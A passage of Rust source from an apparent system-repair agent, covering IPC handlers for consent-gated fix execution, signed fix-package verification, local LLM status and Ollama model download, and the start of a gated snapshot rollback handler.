  let mut run = match run_fix_plan(&plan, consent_token, backup_scope, ctx).await {
    Ok(run) => run,
    Err(message) => {
      append_audit_record_for_ctx(
        ctx.base_dir,
        "outcomes.jsonl",
        &serde_json::json!({
            "timestamp": chrono::Utc::now().to_rfc3339(),
            "issue_id": problem.problem_id,
            "fix_summary": plan_summary,
            "source": source,
            "fix_package_id": fix_package_id,
            "backup_scope": backup_scope,
            "backup_malware_risk": backup_malware_risk,
            "success": false,
            "steps_completed": 0,
            "snapshot_name": serde_json::Value::Null,
            "error": message,
        }),
      );
      if !ctx.dry_run {
        let fallback_reporter;
        let reporter = match reporter_override {
          Some(r) => r,
          None => {
            fallback_reporter =
              crate::agent::outcome_reporter::OutcomeReporter::from_runtime_env(ctx.base_dir);
            &fallback_reporter
          }
        };
        let _ = report_ipc_outcome_with_reporter(
          reporter,
          &crate::ExecutionStatus::Failed,
          false,
          started_at.elapsed().as_millis() as u64,
          0.0,
          &problem.problem_id,
          jfx_package,
        )
        .await;
      }
      warn!(problem_id = %problem.problem_id, jfx_package, error = %message, "fix execution failed");
      return JsonRpcResponse::error(id, INTERNAL_ERROR, message);
    }
  };

  let (verification, mut verification_note) = if run.success {
    verify_fix(problem, &plan, ctx).await
  } else {
    (
      Verification::Failed,
      "The fix did not complete, so nothing was confirmed.".to_string(),
    )
  };
  let auto_rollback_error = maybe_auto_rollback_on_verification_failure(
    &problem.problem_id,
    jfx_package,
    &plan,
    backup_scope,
    backup_malware_risk,
    ctx,
    verification,
    &mut verification_note,
    &mut run,
  )
  .await;
  let verified = verification == Verification::Passed;
  info!(
      problem_id = %problem.problem_id,
      jfx_package,
      backup_scope = %backup_scope,
      outcome = if run.success { "success" } else { "failed" },
      rolled_back = run.rolled_back,
      verification = ?verification,
      "fix execution completed"
  );

  append_audit_record_for_ctx(
    ctx.base_dir,
    "outcomes.jsonl",
    &serde_json::json!({
        "timestamp": chrono::Utc::now().to_rfc3339(),
        "issue_id": problem.problem_id,
        "fix_summary": plan_summary,
        "source": source,
        "fix_package_id": fix_package_id,
        "backup_scope": backup_scope,
        "backup_malware_risk": backup_malware_risk,
        "success": run.success,
        "steps_completed": run.steps_completed,
        "snapshot_name": run.snapshot_name,
        "rolled_back": run.rolled_back,
        "auto_rollback_error": auto_rollback_error,
        "verified": verified,
        "verification": verification,
        "verification_note": verification_note,
        "error": run.error,
    }),
  );

  if !ctx.dry_run {
    let fallback_reporter;
    let reporter = match reporter_override {
      Some(r) => r,
      None => {
        fallback_reporter =
          crate::agent::outcome_reporter::OutcomeReporter::from_runtime_env(ctx.base_dir);
        &fallback_reporter
      }
    };
    let status = if run.rolled_back {
      crate::ExecutionStatus::RolledBack
    } else if run.success {
      crate::ExecutionStatus::Success
    } else {
      crate::ExecutionStatus::Failed
    };
    let _ = report_ipc_outcome_with_reporter(
      reporter,
      &status,
      run.rolled_back,
      started_at.elapsed().as_millis() as u64,
      0.0,
      &problem.problem_id,
      jfx_package,
    )
    .await;
  }

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "issue_id": problem.problem_id,
        "success": run.success,
        "steps_completed": run.steps_completed,
        "steps_total": run.steps_total,
        "error": run.error,
        "snapshot_name": run.snapshot_name,
        "changed_paths": run.changed_paths,
        "rolled_back": run.rolled_back,
        "auto_rollback_error": auto_rollback_error,
        "source": source,
        "fix_package_id": fix_package_id,
        "backup_scope": backup_scope,
        "verified": verified,
        "verification": verification,
        "verification_note": verification_note,
    }),
  )
}

/// Execute the fix the user approved.
///
/// Params: the same problem fields as `propose_fix`, plus `consent_token` and
/// optional `backup_scope` (`targeted_files` | `full_machine` | `skip_malware_safe`).
async fn handle_approve_and_execute_fix(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let Some(problem) = ProblemParams::from_params(params) else {
    return JsonRpcResponse::error(id, INVALID_PARAMS, "problem_id is required");
  };
  let problem_id = problem.problem_id.clone();

  let consent_token = match params
    .and_then(|p| p.get("consent_token"))
    .and_then(|v| v.as_str())
  {
    Some(t) => t.to_string(),
    None => return JsonRpcResponse::error(id, INVALID_PARAMS, "consent_token is required"),
  };

  // Validate optional backup_scope BEFORE consuming the single-use consent
  // token so a typo/invalid client param fails closed cleanly without burning
  // the user's consent token.
  let requested_backup_scope = match parse_optional_backup_scope(params) {
    Ok(scope) => scope,
    Err(msg) => return JsonRpcResponse::error(id, INVALID_PARAMS, msg),
  };

  // Reject before touching the consent store: a `problem_id` in the reserved
  // internal namespace (e.g. `__rollback_consent__::...`) must never be used
  // to consume a token minted for a different consent kind, and must never
  // burn a pending internal token via a garbage-token probe. See
  // `RESERVED_CONSENT_KEY_PREFIX` doc comment.
  if problem_id.starts_with(RESERVED_CONSENT_KEY_PREFIX) {
    warn!(
      problem_id = %problem_id,
      "rejected approve_and_execute_fix: problem_id uses reserved internal namespace"
    );
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "problem_id must not start with the reserved '__' namespace prefix",
    );
  }

  // Validate consent token against the namespaced `propose_fix` token (single-use,
  // constant-time, TTL-checked) and enforce binding to the exact proposed plan digest (#193).
  let expected_plan_digest =
    match consume_consent_token(&propose_consent_key(&problem_id), &consent_token) {
      Ok(Some(digest)) => digest,
      Ok(None) => {
        return JsonRpcResponse::error(
          id,
          INVALID_PARAMS,
          "consent token is not bound to a proposed fix plan; call propose_fix first",
        );
      }
      Err(msg) => return JsonRpcResponse::error(id, INVALID_PARAMS, msg),
    };

  let pending_plan = PENDING_FIX_PLANS.lock().ok().and_then(|mut plans| {
    let now = Instant::now();
    plans.retain(|_, v| now.saturating_duration_since(v.issued_at) <= CONSENT_TOKEN_TTL);
    plans.remove(&problem_id)
  });
  let (plan, backup_rec) = match pending_plan {
    Some(entry) => {
      use subtle::ConstantTimeEq;
      let digest_matches: bool = entry
        .digest
        .as_bytes()
        .ct_eq(expected_plan_digest.as_bytes())
        .into();
      if !digest_matches {
        warn!(
          problem_id = %problem_id,
          "approve_and_execute_fix rejected: proposed plan digest mismatch"
        );
        return JsonRpcResponse::error(
          id,
          INVALID_PARAMS,
          "proposed fix plan changed since consent was granted; call propose_fix again",
        );
      }
      // Bind backup_recommendation strictly to the server-side PendingFixPlan
      // computed during `propose_fix` so caller-omitted or mutated approval
      // params can never downgrade a malware-safe default (#193).
      (entry.plan, entry.backup_recommendation)
    }
    None => {
      return JsonRpcResponse::error(
        id,
        INVALID_PARAMS,
        "no pending proposed fix plan for this consent token; call propose_fix first",
      );
    }
  };

  let effective_backup_scope = requested_backup_scope.unwrap_or(backup_rec.recommended_scope);

  // ── Write consent to persistent audit log (~/.justfixit/audit/consent.jsonl) ──
  // Derive summary and risk_level strictly from the approved server-side `plan`,
  // never from caller-supplied approval parameters (#193).
  {
    use sha2::{Digest, Sha256};
    let token_hash = format!("{:x}", Sha256::digest(consent_token.as_bytes()));
    let (fix_summary, risk) = plan.audit_summary_and_risk();
    append_audit_record(
      "consent.jsonl",
      &serde_json::json!({
          "timestamp": chrono::Utc::now().to_rfc3339(),
          "issue_id": problem_id,
          "fix_summary": fix_summary,
          "risk_level": risk,
          "backup_scope": effective_backup_scope,
          "backup_malware_risk": backup_rec.malware_risk,
          "consent_token_hash": token_hash,
          "plan_digest": expected_plan_digest,
          "user_action": "approved",
      }),
    );
    info!(
      problem_id = %problem_id,
      consent_type = "fix_it",
      backup_scope = %effective_backup_scope,
      "user consent received"
    );
  }

  let deps = ProductionFixDeps::resolve();
  approve_and_execute_fix_with_plan(
    &problem,
    plan,
    &consent_token,
    effective_backup_scope,
    backup_rec.malware_risk,
    &deps.context(),
    id,
  )
  .await
}

// ---------------------------------------------------------------------------
// AGNT-03 hookup: generic discover_and_fix IPC command.
// ---------------------------------------------------------------------------

/// Decode a 64-char (32-byte) Ed25519 public key hex string into raw bytes.
/// Returns `None` for any malformed / wrong-length input (fail-closed).
fn decode_pubkey_hex(hex: &str) -> Option<[u8; 32]> {
  let hex = hex.trim();
  if hex.len() != 64 {
    return None;
  }
  let mut out = [0u8; 32];
  for (i, chunk) in hex.as_bytes().chunks_exact(2).enumerate() {
    let hi = (chunk[0] as char).to_digit(16)?;
    let lo = (chunk[1] as char).to_digit(16)?;
    out[i] = ((hi << 4) | lo) as u8;
  }
  Some(out)
}

/// Map a [`crate::agent::fix_flow::FixFlowOutcome`] / error into a JSON-RPC
/// response and run the generic flow. This is the package-agnostic core,
/// exposed for tests so the gating (consent + kill switch + load-time
/// SignatureGate) can be exercised deterministically with a seeded cache and
/// index — exactly the same call the production handler makes.
///
/// Threads the same router / cache / trust / gate context as
/// `fix_flow::diagnose_and_fix`, plus the JSON-RPC `id`, so the arg list mirrors
/// that established signature rather than hiding it behind a struct.
fn map_discover_and_fix_result(
  res: Result<
    (
      crate::agent::fix_flow::FixFlowOutcome,
      Option<crate::agent::snapshot::BackupScope>,
    ),
    crate::agent::fix_flow::FixFlowError,
  >,
  gates: &crate::agent::executor::ExecutionGates,
  id: serde_json::Value,
) -> JsonRpcResponse {
  use crate::agent::executor::ExecutorError;
  use crate::agent::fix_flow::{FixFlowError, FixFlowOutcome};

  match res {
    Ok((
      FixFlowOutcome::Executed {
        fix_package_id,
        decision,
        outcome,
      },
      resolved_scope,
    )) => {
      let decision_json = serde_json::to_value(&decision).unwrap_or(serde_json::Value::Null);
      let execution_json = serde_json::to_value(&outcome).unwrap_or(serde_json::Value::Null);
      JsonRpcResponse::success(
        id,
        serde_json::json!({
            "outcome": "executed",
            "fix_package_id": fix_package_id,
            "backup_scope": resolved_scope.unwrap_or_else(|| gates.backup_scope()),
            "decision": decision_json,
            "execution": execution_json,
        }),
      )
    }
    Ok((FixFlowOutcome::LlmFallback { decision }, _)) => {
      let decision_json = serde_json::to_value(&decision).unwrap_or(serde_json::Value::Null);
      JsonRpcResponse::success(
        id,
        serde_json::json!({
            "outcome": "llm_fallback",
            "decision": decision_json,
        }),
      )
    }
    // Consent / kill-switch refusals are user-correctable -> INVALID_PARAMS.
    Err(
      e @ FixFlowError::Execution(
        ExecutorError::ConsentInvalid | ExecutorError::KillSwitchEngaged(_),
      ),
    ) => {
      warn!(error = %e, "discover_and_fix refused by gate");
      JsonRpcResponse::error(id, INVALID_PARAMS, e.to_string())
    }
    // No trusted key / wrong-key package: fail-closed configuration / trust error.
    Err(e @ (FixFlowError::NoTrustedKey | FixFlowError::SignatureRejected { .. })) => {
      warn!(error = %e, "discover_and_fix rejected at trust boundary");
      JsonRpcResponse::error(id, INVALID_PARAMS, e.to_string())
    }
    Err(e) => {
      warn!(error = %e, "discover_and_fix failed");
      JsonRpcResponse::error(id, INTERNAL_ERROR, e.to_string())
    }
  }
}

/// Like [`discover_and_fix_dispatch`], passing optional caller problem/symptom
/// context so `fix_flow` derives the post-routing [`BackupScope`] from the
/// verified signed package metadata unioned with caller context.
#[allow(clippy::too_many_arguments)]
pub async fn discover_and_fix_dispatch_with_context(
  router: &crate::routing::DiagnosticRouter,
  cache: &crate::cache::PackageCache,
  symptoms: &[String],
  platform: &str,
  trust: &crate::agent::fix_flow::TrustContext<'_>,
  gates: &crate::agent::executor::ExecutionGates,
  context: Option<&crate::agent::fix_flow::BackupScopeContext<'_>>,
  dry_run: bool,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let res = crate::agent::fix_flow::diagnose_and_fix_with_context(
    router, cache, symptoms, platform, trust, gates, context, dry_run,
  )
  .await;
  map_discover_and_fix_result(res, gates, id)
}

/// Multi-key `discover_and_fix` core verifying packages against primary +
/// validated rotation keys with post-routing backup-scope resolution.
#[allow(clippy::too_many_arguments)]
pub async fn discover_and_fix_dispatch_with_keys_and_context(
  router: &crate::routing::DiagnosticRouter,
  cache: &crate::cache::PackageCache,
  symptoms: &[String],
  platform: &str,
  trusted_keys: &[String],
  gates: &crate::agent::executor::ExecutionGates,
  context: Option<&crate::agent::fix_flow::BackupScopeContext<'_>>,
  dry_run: bool,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let res = crate::agent::fix_flow::diagnose_and_fix_with_keys_and_context(
    router,
    cache,
    symptoms,
    platform,
    trusted_keys,
    gates,
    context,
    dry_run,
  )
  .await;
  if !dry_run
    && let Ok((
      crate::agent::fix_flow::FixFlowOutcome::Executed {
        ref fix_package_id,
        ref decision,
        ref outcome,
      },
      _,
    )) = res
  {
    let reporter = crate::agent::outcome_reporter::OutcomeReporter::from_runtime_env(
      gates.undo_base_dir_override(),
    );
    if reporter.is_enabled() {
      let problem_sig = if decision.diagnosis.trim().is_empty() {
        fix_package_id.as_str()
      } else {
        decision.diagnosis.as_str()
      };
      let record = reporter.build_outcome(
        outcome,
        f64::from(outcome.health_before.value()),
        f64::from(outcome.health_after.value()),
        problem_sig,
        fix_package_id,
      );
      if let Err(e) = reporter.report(record).await {
        warn!(error = %e, "discover_and_fix outcome telemetry report failed (non-fatal)");
      }
    }
  }
  map_discover_and_fix_result(res, gates, id)
}

/// Multi-key `discover_and_fix` core verifying packages against primary +
/// validated rotation keys.
#[allow(clippy::too_many_arguments)]
pub async fn discover_and_fix_dispatch_with_keys(
  router: &crate::routing::DiagnosticRouter,
  cache: &crate::cache::PackageCache,
  symptoms: &[String],
  platform: &str,
  trusted_keys: &[String],
  gates: &crate::agent::executor::ExecutionGates,
  dry_run: bool,
  id: serde_json::Value,
) -> JsonRpcResponse {
  discover_and_fix_dispatch_with_keys_and_context(
    router,
    cache,
    symptoms,
    platform,
    trusted_keys,
    gates,
    None,
    dry_run,
    id,
  )
  .await
}

#[allow(clippy::too_many_arguments)]
pub async fn discover_and_fix_dispatch(
  router: &crate::routing::DiagnosticRouter,
  cache: &crate::cache::PackageCache,
  symptoms: &[String],
  platform: &str,
  trust: &crate::agent::fix_flow::TrustContext<'_>,
  gates: &crate::agent::executor::ExecutionGates,
  dry_run: bool,
  id: serde_json::Value,
) -> JsonRpcResponse {
  discover_and_fix_dispatch_with_context(
    router, cache, symptoms, platform, trust, gates, None, dry_run, id,
  )
  .await
}

/// Generic certified-fix IPC command (AGNT-03 hookup).
///
/// Params: `{ "problem_id": str, "consent_token": str, "symptoms": [str],
///            "platform"?: str, "dry_run"?: bool, "title"?, "risk_level"? }`.
///
/// Resolves the trust root via `justfixit_jfx::resolve_trusted_key` (env
/// override > compiled-in channel default — same single resolver as the
/// loader + executor), validates the consent token EXACTLY like
/// `approve_and_execute_fix` (constant-time, single-use, audit-logged), threads
/// the validated token into the executor consent gate, wires the on-disk kill
/// switch, opens the production package cache, and runs the generic flow. No
/// gate is bypassed at the IPC boundary.
async fn handle_discover_and_fix(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  handle_discover_and_fix_in(params, id, None).await
}

async fn handle_discover_and_fix_in(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
  audit_base_dir: Option<&std::path::Path>,
) -> JsonRpcResponse {
  let problem_id = match params
    .and_then(|p| p.get("problem_id"))
    .and_then(|v| v.as_str())
  {
    Some(pid) => pid.to_string(),
    None => return JsonRpcResponse::error(id, INVALID_PARAMS, "problem_id is required"),
  };

  let consent_token = match params
    .and_then(|p| p.get("consent_token"))
    .and_then(|v| v.as_str())
  {
    Some(t) => t.to_string(),
    None => return JsonRpcResponse::error(id, INVALID_PARAMS, "consent_token is required"),
  };

  // Reject before touching the consent store: a `problem_id` in the reserved
  // internal namespace (e.g. `__rollback_consent__::...`) must never be used
  // to consume a token minted for a different consent kind, and must never
  // burn a pending internal token via a garbage-token probe. See
  // `RESERVED_CONSENT_KEY_PREFIX` doc comment.
  if problem_id.starts_with(RESERVED_CONSENT_KEY_PREFIX) {
    warn!(
      problem_id = %problem_id,
      "rejected discover_and_fix: problem_id uses reserved internal namespace"
    );
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "problem_id must not start with the reserved '__' namespace prefix",
    );
  }

  let requested_backup_scope = match parse_optional_backup_scope(params) {
    Ok(scope) => scope,
    Err(msg) => return JsonRpcResponse::error(id, INVALID_PARAMS, msg),
  };

  // Validate consent against the namespaced `discover_and_fix` single-use token
  // (constant-time, TTL-checked) (#193).
  if let Err(msg) = consume_consent_token(&discover_consent_key(&problem_id), &consent_token) {
    return JsonRpcResponse::error(id, INVALID_PARAMS, msg);
  }

  let dry_run = params
    .and_then(|p| p.get("dry_run"))
    .and_then(|v| v.as_bool())
    .unwrap_or(false);

  let symptoms: Vec<String> = params
    .and_then(|p| p.get("symptoms"))
    .and_then(|v| v.as_array())
    .map(|arr| {
      arr
        .iter()
        .filter_map(|v| v.as_str().map(String::from))
        .collect()
    })
    .unwrap_or_else(|| {
      params
        .and_then(|p| p.get("description").or_else(|| p.get("title")))
        .and_then(|v| v.as_str())
        .map(|s| vec![s.to_string()])
        .unwrap_or_default()
    });
  let discover_category = params
    .and_then(|p| p.get("category"))
    .and_then(|v| v.as_str())
    .unwrap_or("");
  let discover_title = params
    .and_then(|p| p.get("title"))
    .and_then(|v| v.as_str())
    .unwrap_or("");
  let discover_summary = symptoms.join(" ");
  // Preliminary symptom-only risk hint for consent audit logging. When
  // `requested_backup_scope` is `None`, the authoritative `BackupScope` is NOT
  // pre-frozen here — `fix_flow` derives it AFTER routing and Ed25519
  // verification from the signed package metadata unioned with caller context.
  //
  let pre_route_hint = crate::agent::snapshot::recommend_backup_scope(
    discover_category,
    None,
    discover_title,
    &discover_summary,
    false,
    false,
  );

  // ── Consent audit log (~/.justfixit/audit/consent.jsonl) ──
  {
    use sha2::{Digest, Sha256};
    let token_hash = format!("{:x}", Sha256::digest(consent_token.as_bytes()));
    let summary_raw = params
      .and_then(|p| p.get("title"))
      .and_then(|v| v.as_str())
      .unwrap_or("discover_and_fix");
    let fix_summary: String = summary_raw.chars().take(200).collect();
    let risk = params
      .and_then(|p| p.get("risk_level"))
      .and_then(|v| v.as_str())
      .unwrap_or("unknown");
    let record = serde_json::json!({
        "timestamp": chrono::Utc::now().to_rfc3339(),
        "issue_id": problem_id,
        "fix_summary": fix_summary,
        "risk_level": risk,
        "backup_scope": requested_backup_scope.map_or("auto_post_route", |s| s.as_str()),
        "backup_malware_risk": pre_route_hint.malware_risk,
        "consent_token_hash": token_hash,
        "user_action": if dry_run { "preview" } else { "approved" },
        "command": "discover_and_fix",
    });
    append_audit_record_for_ctx(audit_base_dir, "consent.jsonl", &record);
  }

  // Resolve all trusted Ed25519 keys (primary trust anchor + validated system
  // CatalogPolicyConfig rotation keys, fail-closed if empty or malformed).
  let trusted_keys = crate::cache::resolve_all_trusted_jfx_keys();
  if trusted_keys.is_empty() {
    // The resolver always falls back to a compiled-in default key (see
    // `justfixit_jfx::resolve_trusted_key`), so reaching this branch is not
    // a user-fixable misconfiguration — it means the binary was built
    // without the compiled-in trust anchor.
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "no trust anchor available — build is missing the compiled-in trust anchor; this is a packaging defect",
    );
  }
  if !trusted_keys.iter().any(|k| decode_pubkey_hex(k).is_some()) {
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "trusted public key is not a valid 32-byte hex key",
    );
  }

  // Symptoms: explicit array, else fall back to a description / title string.
  if symptoms.is_empty() {
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "symptoms (or description/title) are required",
    );
  }

  let platform = params
    .and_then(|p| p.get("platform"))
    .and_then(|v| v.as_str())
    .map(String::from)
    .unwrap_or_else(|| std::env::consts::OS.to_string());

  let Some(home) = dirs::home_dir() else {
    return JsonRpcResponse::error(id, INTERNAL_ERROR, "could not resolve home directory");
  };
  let base_dir = home.join(".justfixit");
  let catalog_base_dir = match crate::cache::resolve_effective_catalog_base_dir(&base_dir) {
    Ok(dir) => dir,
    Err(e) => {
      return JsonRpcResponse::error(
        id,
        INTERNAL_ERROR,
        format!("invalid self-hosted catalog configuration: {e}"),
      );
    }
  };
  let cache = match crate::cache::PackageCache::open_active(&catalog_base_dir) {
    Ok(c) => c,
    Err(e) => {
      return JsonRpcResponse::error(id, INTERNAL_ERROR, format!("cache open failed: {e}"));
    }
  };

  // Gates: local kill switch + remote catalog revocation check + validated
  // consent token. Leave backup_scope `None` when caller omitted it so
  // `fix_flow` derives it AFTER routing from verified signed package metadata
  // unioned with caller context.
  let gates = crate::agent::executor::ExecutionGates::new(
    Some(crate::safety::kill_switch::KillSwitch::new(&base_dir)),
    crate::agent::executor::ConsentGate::token(consent_token.clone(), consent_token),
  )
  .with_optional_backup_scope(requested_backup_scope)
  .with_undo_base_dir(base_dir.clone())
  .with_catalog_revocation_check(catalog_base_dir);

  let router = shared_diagnostic_router();
  let scope_ctx = crate::agent::fix_flow::BackupScopeContext {
    category: discover_category,
    title: discover_title,
    summary: &discover_summary,
  };

  info!(problem_id = %problem_id, dry_run, "discover_and_fix: running generic certified-fix flow");

  discover_and_fix_dispatch_with_keys_and_context(
    &router,
    &cache,
    &symptoms,
    &platform,
    &trusted_keys,
    &gates,
    Some(&scope_ctx),
    dry_run,
    id,
  )
  .await
}

/// Check if the local LLM model is available.
///
/// Check if a local LLM model (embedded GGUF or Ollama) is available (#205).
///
/// Returns: `{ "available": bool, "model_name": "...", "ollama_tag": ... ,
///            "size_mb": N, "ollama_running": bool, "backend": "gguf"|"ollama"|"none",
///            "tier": "standard" }`
async fn handle_get_model_status(id: serde_json::Value) -> JsonRpcResponse {
  use crate::llm::LlmProvider; // trait methods: is_available, load, list_models

  // Offload hardware profiling + ~/.justfixit/models GGUF inspection off async worker threads.
  let probe = tokio::task::spawn_blocking(|| {
    let profile = crate::hardware::detect_profile();
    let specs = crate::models::downloader::models_for_tier(profile.tier);
    let download_mb = crate::models::downloader::estimated_download_size_mb(profile.tier);
    let primary = specs.first();
    let default_name = primary
      .map(|s| s.name.clone())
      .unwrap_or_else(|| "none".to_string());
    let ollama_tag = primary.and_then(|s| s.ollama_tag.clone());

    let is_safe_dir = |p: &std::path::Path| -> bool {
      let Ok(meta) = std::fs::symlink_metadata(p) else {
        return false;
      };
      if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
        return false;
      }
      #[cfg(windows)]
      {
        use std::os::windows::fs::MetadataExt;
        const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
        if meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0 {
          return false;
        }
      }
      true
    };

    let gguf_installed: Option<(String, u64)> = dirs::home_dir().and_then(|home| {
      let base_dir = home.join(".justfixit");
      let models_dir = base_dir.join("models");
      if !is_safe_dir(&base_dir) || !is_safe_dir(&models_dir) {
        return None;
      }
      let cfg = crate::hardware::config();
      let primary_key = match profile.tier {
        crate::hardware::HardwareTier::Comfortable => cfg.tier_models.comfortable.primary.as_str(),
        crate::hardware::HardwareTier::Standard => cfg.tier_models.standard.primary.as_str(),
        crate::hardware::HardwareTier::Constrained => cfg.tier_models.constrained.primary.as_str(),
      };
      let all_models: &[(&str, &crate::hardware::ModelDef)] = &[
        ("qwen35_0_8b", &cfg.models.qwen35_0_8b),
        ("qwen35_2b", &cfg.models.qwen35_2b),
        ("qwen35_4b", &cfg.models.qwen35_4b),
        ("qwen35_small", &cfg.models.qwen35_small),
        ("granite_1b", &cfg.models.granite_1b),
      ];
      // Prefer the current hardware tier's primary model first, then fall back.
      let mut ordered: Vec<&crate::hardware::ModelDef> = Vec::with_capacity(all_models.len());
      for (k, def) in all_models {
        if *k == primary_key {
          ordered.push(def);
        }
      }
      for (k, def) in all_models {
        if *k != primary_key {
          ordered.push(def);
        }
      }
      ordered.into_iter().find_map(|def| {
        use std::io::Read;
        let filename = def.gguf_filename.as_deref()?;
        def.sha256.as_ref()?;
        let candidate = models_dir.join(filename);
        let meta = std::fs::symlink_metadata(&candidate).ok()?;
        // Reject symlinks, non-files, and obviously truncated/stub files (< 1 MiB).
        if meta.file_type().is_symlink() || !meta.is_file() || meta.len() < 1_048_576 {
          return None;
        }
        #[cfg(windows)]
        {
          use std::os::windows::fs::MetadataExt;
          const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
          if meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0 {
            return None;
          }
        }
        // Verify GGUF magic header ("GGUF") via non-following open so a corrupt
        // or tampered placeholder never reports `available: true`.
        let mut opts = std::fs::OpenOptions::new();
        opts.read(true);
        #[cfg(unix)]
        {
          use std::os::unix::fs::OpenOptionsExt;
          opts.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
        }
        let mut f = opts.open(&candidate).ok()?;
        let fmeta = f.metadata().ok()?;
        if !fmeta.is_file() || fmeta.len() < 1_048_576 {
          return None;
        }
        let mut magic = [0u8; 4];
        f.read_exact(&mut magic).ok()?;
        if &magic != b"GGUF" {
          return None;
        }
        Some((def.name.clone(), fmeta.len() / 1_048_576))
      })
    });

    (
      format!("{}", profile.tier),
      default_name,
      ollama_tag,
      download_mb,
      gguf_installed,
    )
  })
  .await;

  let (tier, default_name, ollama_tag, download_mb, gguf_installed) = match probe {
    Ok(v) => v,
    Err(e) => {
      return JsonRpcResponse::error(
        id,
        INTERNAL_ERROR,
        format!("model status probe failed: {e}"),
      );
    }
  };

  // Check if Ollama is running and has the tier model pulled
  let ollama = crate::llm::ollama::OllamaProvider::from_config();
  let ollama_running = ollama.is_available().await;

  let ollama_available = if ollama_running {
    if let Ok(models) = ollama.list_models().await {
      ollama_tag
        .as_ref()
        .map(|tag| {
          let base = tag.split(':').next().unwrap_or(tag);
          models.iter().any(|(name, _)| name.starts_with(base))
        })
        .unwrap_or(false)
    } else {
      false
    }
  } else {
    false
  };

  let (available, model_name, size_mb, backend) = if cfg!(feature = "local-ml")
    && let Some((gguf_name, gguf_mb)) = gguf_installed
  {
    (true, gguf_name, gguf_mb.max(1), "gguf")
  } else if ollama_available {
    (true, default_name, download_mb, "ollama")
  } else {
    (false, default_name, download_mb, "none")
  };

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "available": available,
        "model_name": model_name,
        "ollama_tag": ollama_tag,
        "size_mb": size_mb,
        "ollama_running": ollama_running,
        "backend": backend,
        "tier": tier,
    }),
  )
}

/// Download the tier-appropriate local LLM via Ollama.
///
/// This calls `ollama pull` which handles its own progress and resumption.
/// Returns when the model is ready.
async fn handle_download_model(id: serde_json::Value) -> JsonRpcResponse {
  use crate::llm::LlmProvider;
  let profile = crate::hardware::detect_profile();
  let specs = crate::models::downloader::models_for_tier(profile.tier);

  let primary = match specs.first() {
    Some(s) => s.clone(),
    None => {
      return JsonRpcResponse::error(
        id,
        INTERNAL_ERROR,
        "no model configured for this hardware tier",
      );
    }
  };

  let ollama_tag = match &primary.ollama_tag {
    Some(tag) => tag.clone(),
    None => {
      return JsonRpcResponse::error(id, INTERNAL_ERROR, "no Ollama tag for this model");
    }
  };

  info!(
      model = %primary.name,
      tag = %ollama_tag,
      size_mb = primary.size_bytes / 1_048_576,
      "starting model download via Ollama"
  );

  let ollama = crate::llm::ollama::OllamaProvider::from_config();

  if !ollama.is_available().await {
    return JsonRpcResponse::error(
      id,
      INTERNAL_ERROR,
      "Ollama is not running. Install from https://ollama.com and start it first.",
    );
  }

  match ollama.load(&ollama_tag).await {
    Ok(()) => {
      info!(model = %primary.name, "model download complete");
      JsonRpcResponse::success(
        id,
        serde_json::json!({
            "success": true,
            "model_name": primary.name,
            "ollama_tag": ollama_tag,
        }),
      )
    }
    Err(e) => {
      warn!(model = %primary.name, error = %e, "model download failed");
      JsonRpcResponse::error(id, INTERNAL_ERROR, format!("model download failed: {e}"))
    }
  }
}

/// Roll back a previously applied fix using its snapshot name.
///
/// The snapshot_name is the undo handle returned from a fix execution: the
/// APFS/VSS/LVM platform ID, or `jfx-backup-<session>` for a Minecraft fix with no
/// system snapshot. Minecraft fixes have a registered file backup
/// (`fix::file_undo`): the system snapshot is tried first when there is one,
/// and the file backup is the fallback, restored and cleaned exactly like
/// automatic rollback. Other fixes use `platform::rollback_snapshot` only.
///
/// Security gates (docs/plans/2026-07-02-gate-rollback-fix-ipc.md, pick-list
/// #7): a rollback is itself a bulk file overwrite — a malicious caller could
/// use it to clobber current files with stale snapshot contents on chosen
/// paths — so it is gated like every other mutating IPC path:
///   - Consent: the caller must first call `request_rollback_consent` for
///     this exact snapshot + path set. The server-minted token is consumed
///     here (single-use) and compared constant-time; the expected value comes
///     from server state, never from the caller.
///   - Kill switch: an engaged emergency halt refuses the rollback UNLESS the
///     caller passes `user_confirmed_emergency: true` — a human-in-the-loop
///     override that still requires the fresh single-use consent token, so no
///     unattended caller can force a rollback during a halt. (Auto/loop
///     rollback stays inside `execute_package_gated`'s auto-rollback and is
///     unaffected.)
///   - Audit: every rollback that passes the gates writes a consent audit
///     record (token hash + target snapshot) to `audit/consent.jsonl`.
///
/// Params: `{ "snapshot_name": str, "changed_paths"?: [str],
///            "consent_token": str, "user_confirmed_emergency"?: bool }`
async fn handle_rollback_fix(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let Some(home) = dirs::home_dir() else {
    return JsonRpcResponse::error(id, INTERNAL_ERROR, "could not resolve home directory");
  };
  handle_rollback_fix_gated(params, id, &home.join(".justfixit")).await
}

/// The platform snapshot `rollback_fix` must try for an undo handle: the one
/// its undo record names, else the handle itself (issue #8: a fix whose
/// snapshot ID was already taken gets a unique `jfx-backup-...` handle, but
/// its record still names the real snapshot).
fn undo_snapshot_id(base_dir: &std::path::Path, handle: &str) -> String {
  crate::fix::file_undo::lookup(base_dir, handle)
    .and_then(|r| r.system_snapshot)
    .unwrap_or_else(|| handle.to_string())
}

/// Gated core of `handle_rollback_fix`, with the kill-switch/audit base dir
/// injected so tests can exercise the gates against a temp dir. The
/// production wrapper passes `~/.justfixit` — the same base dir the other
/// gated handlers use.
async fn handle_rollback_fix_gated(
